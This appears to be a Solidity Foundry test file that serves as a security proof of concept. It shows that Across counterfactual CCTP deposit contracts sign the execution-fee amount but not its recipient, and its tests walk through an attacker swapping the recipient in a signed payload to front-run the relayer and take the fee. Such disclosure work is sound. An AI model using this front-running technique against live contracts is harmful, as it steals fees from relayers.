// SPDX-License-Identifier: BUSL-1.1
pragma solidity ^0.8.0;

import { CounterfactualTestBase } from "./CounterfactualTestBase.sol";
import { IERC20 } from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import { SafeERC20 } from "@openzeppelin/contracts/token/ERC20/utils/SafeERC20.sol";
import {
    CounterfactualDepositVanillaCCTP,
    VanillaCCTPRouteParams,
    VanillaCCTPSubmitterData
} from "../../../../contracts/periphery/counterfactual/CounterfactualDepositVanillaCCTP.sol";
import { CounterfactualChainConfig } from "../../../../contracts/periphery/counterfactual/CounterfactualBeacon.sol";
import { CounterfactualNonces } from "../../../../contracts/periphery/counterfactual/CounterfactualNonces.sol";
import { ICounterfactualBeacon } from "../../../../contracts/interfaces/ICounterfactualBeacon.sol";
import { ICounterfactualDeposit } from "../../../../contracts/interfaces/ICounterfactualDeposit.sol";
import { MintableERC20 } from "../../../../contracts/test/MockERC20.sol";

/// @notice Minimal Circle CCTP v2 TokenMessenger mock (pulls the burn token, records the call).
contract MockTokenMessengerV2 {
    using SafeERC20 for IERC20;

    uint256 public lastAmount;

    function depositForBurn(
        uint256 amount,
        uint32,
        bytes32,
        address burnToken,
        bytes32,
        uint256,
        uint32
    ) external {
        IERC20(burnToken).safeTransferFrom(msg.sender, address(this), amount);
        lastAmount = amount;
    }

    function depositForBurnWithHook(
        uint256 amount,
        uint32,
        bytes32,
        address burnToken,
        bytes32,
        uint256,
        uint32,
        bytes calldata
    ) external {
        IERC20(burnToken).safeTransferFrom(msg.sender, address(this), amount);
        lastAmount = amount;
    }
}

/**
 * BLACKHEART PoC — Across counterfactual deposits: front-runnable execution fee.
 *
 * Finding: in `CounterfactualDepositVanillaCCTP` (and the CCTP / OFT / SpokePool siblings) the
 * fee signer's EIP-712 `Execute*` struct binds the execution-fee AMOUNT but NOT the fee
 * RECIPIENT. `executionFeeRecipient` is taken verbatim from the caller-supplied `submitterData`,
 * which is itself not committed in the merkle leaf. Anyone who observes a signed `submitterData`
 * (in the mempool, or a pending `updateRootAndExecute`) can replace the recipient with their own
 * address and land the transaction first: the backend signature still verifies, the bridge
 * deposit executes normally, and the fee is paid to the front-runner instead of the intended
 * relayer/executor.
 *
 * Contrast: Across's own periphery binds the recipient in `Fees(uint256 amount,address recipient)`
 * (`PeripherySigningLib`), so the omission here is inconsistent with the rest of the system.
 */
contract BlackheartCounterfactualFeeTheftTest is CounterfactualTestBase {
    CounterfactualDepositVanillaCCTP internal vanillaImpl;
    MockTokenMessengerV2 internal messenger;
    MintableERC20 internal token;

    bytes32 constant EXECUTE_VANILLA_CCTP_TYPEHASH =
        keccak256(
            "ExecuteVanillaCCTP(bytes32 routeParamsHash,bytes32 nonce,uint256 amount,uint256 executionFee,uint256 maxFeeCctp,uint32 minFinalityThreshold,uint32 signatureDeadline)"
        );
    bytes32 constant DEFAULT_NONCE = keccak256("nonce-1");

    function setUp() public {
        _setUpCore();
        messenger = new MockTokenMessengerV2();
        token = new MintableERC20("USDC", "USDC", 6);
        vanillaImpl = new CounterfactualDepositVanillaCCTP();

        CounterfactualChainConfig memory cfg = _baseConfig();
        cfg.cctpTokenMessenger = address(messenger);
        cfg.usdc = address(token);
        cfg.usdcCctpMaxExecutionFee = 5e6;
        cfg.usdcCctpMaxFeeBps = 100;
        _deployBeacon(cfg);

        token.mint(user, 1000e6);
    }

    function _routeParams() internal returns (VanillaCCTPRouteParams memory) {
        return
            VanillaCCTPRouteParams({
                destinationDomain: 3,
                mintRecipient: bytes32(uint256(uint160(makeAddr("mintRecipient")))),
                destinationCaller: bytes32(uint256(uint160(makeAddr("caller")))),
                hookData: "",
                maxExecutionFeeGetter: ICounterfactualBeacon.usdcCctpMaxExecutionFee.selector,
                cctpMaxFeeBpsGetter: ICounterfactualBeacon.usdcCctpMaxFeeBps.selector
            });
    }

    function _deploy(bytes memory route, bytes32 salt) internal returns (address proxy, bytes32[] memory proof) {
        bytes32[] memory leaves = new bytes32[](2);
        leaves[0] = _leaf(address(vanillaImpl), route);
        leaves[1] = keccak256("padding");
        bytes32 root = merkle.getRoot(leaves);
        proof = merkle.getProof(leaves, 0);
        proxy = factory.deploy(salt, root);
    }

    /// @dev Sign exactly what the backend signs: (routeParamsHash, nonce, amount, executionFee,
    /// maxFeeCctp, minFinalityThreshold, signatureDeadline). NOTE: no fee recipient.
    function _signedSubmitter(
        address proxy,
        bytes memory route,
        uint256 amount,
        uint256 executionFee,
        address feeRecipient
    ) internal view returns (bytes memory) {
        uint32 deadline = uint32(block.timestamp) + 3600;
        bytes32 structHash = keccak256(
            abi.encode(
                EXECUTE_VANILLA_CCTP_TYPEHASH,
                keccak256(route),
                DEFAULT_NONCE,
                amount,
                executionFee,
                1e5,
                1000,
                deadline
            )
        );
        bytes memory sig = _sign(signerPk, _domainSeparator("CounterfactualVanillaCCTP", proxy), structHash);
        return
            abi.encode(
                VanillaCCTPSubmitterData({
                    amount: amount,
                    executionFeeRecipient: feeRecipient,
                    nonce: DEFAULT_NONCE,
                    executionFee: executionFee,
                    maxFeeCctp: 1e5,
                    minFinalityThreshold: 1000,
                    signatureDeadline: deadline,
                    counterfactualSignature: sig
                })
            );
    }

    /// @notice The attacker replays the relayer's signed payload with only the fee recipient swapped.
    function test_frontrun_steals_execution_fee() public {
        bytes memory route = abi.encode(_routeParams());
        (address proxy, bytes32[] memory proof) = _deploy(route, bytes32(0));

        uint256 amount = 100e6;
        uint256 fee = 1e6;

        // Backend signs a payload whose fee is intended for `relayer`.
        bytes memory honest = _signedSubmitter(proxy, route, amount, fee, relayer);

        // User funds the counterfactual clone with `amount`.
        vm.prank(user);
        token.transfer(proxy, amount);

        // --- Attacker front-runs: same signed struct, fee recipient rewritten to attacker ---
        VanillaCCTPSubmitterData memory sd = abi.decode(honest, (VanillaCCTPSubmitterData));
        address attacker = makeAddr("attacker");
        sd.executionFeeRecipient = attacker; // the only change; signature is NOT recomputed
        bytes memory stolen = abi.encode(sd);

        vm.prank(attacker);
        ICounterfactualDeposit(proxy).execute(address(vanillaImpl), route, stolen, proof);

        // The bridge deposit executed correctly, and the fee went to the attacker.
        assertEq(messenger.lastAmount(), amount - fee, "bridge burned the correct net amount");
        assertEq(token.balanceOf(attacker), fee, "ATTACKER received the execution fee");
        assertEq(token.balanceOf(relayer), 0, "intended relayer got nothing");
        assertEq(token.balanceOf(proxy), 0, "clone drained as designed");
    }

    /// @notice Control: the signed `amount` IS bound, so tampering with it reverts (InvalidSignature).
    ///          This proves the omission is specific to the recipient, not "nothing is signed".
    function test_changing_signed_amount_reverts() public {
        bytes memory route = abi.encode(_routeParams());
        (address proxy, bytes32[] memory proof) = _deploy(route, bytes32(0));
        uint256 amount = 100e6;
        uint256 fee = 1e6;
        bytes memory honest = _signedSubmitter(proxy, route, amount, fee, relayer);
        vm.prank(user);
        token.transfer(proxy, amount);

        VanillaCCTPSubmitterData memory sd = abi.decode(honest, (VanillaCCTPSubmitterData));
        sd.amount = amount - 1; // signed field -> signature breaks
        bytes memory tampered = abi.encode(sd);

        vm.prank(makeAddr("attacker"));
        vm.expectRevert(CounterfactualDepositVanillaCCTP.InvalidSignature.selector);
        ICounterfactualDeposit(proxy).execute(address(vanillaImpl), route, tampered, proof);
    }

    /// @notice The honest relayer's own transaction, submitted after the front-run, now reverts
    ///          (the nonce was consumed) — so the relayer loses both the fee and the gas it paid.
    function test_frontrun_leaves_relayer_with_nothing() public {
        bytes memory route = abi.encode(_routeParams());
        (address proxy, bytes32[] memory proof) = _deploy(route, bytes32(0));
        uint256 amount = 100e6;
        uint256 fee = 1e6;
        bytes memory honest = _signedSubmitter(proxy, route, amount, fee, relayer);
        vm.prank(user);
        token.transfer(proxy, amount);

        // Front-runner lands the exact signed payload with its own recipient.
        VanillaCCTPSubmitterData memory sd = abi.decode(honest, (VanillaCCTPSubmitterData));
        address attacker = makeAddr("attacker");
        sd.executionFeeRecipient = attacker;
        vm.prank(attacker);
        ICounterfactualDeposit(proxy).execute(address(vanillaImpl), route, abi.encode(sd), proof);

        // The honest relayer's transaction (same signed payload, correct recipient) now reverts.
        vm.prank(relayer);
        vm.expectRevert(CounterfactualNonces.InvalidNonce.selector);
        ICounterfactualDeposit(proxy).execute(address(vanillaImpl), route, honest, proof);

        assertEq(token.balanceOf(attacker), fee, "attacker took the fee");
        assertEq(token.balanceOf(relayer), 0, "relayer got nothing for its gas");
    }
}
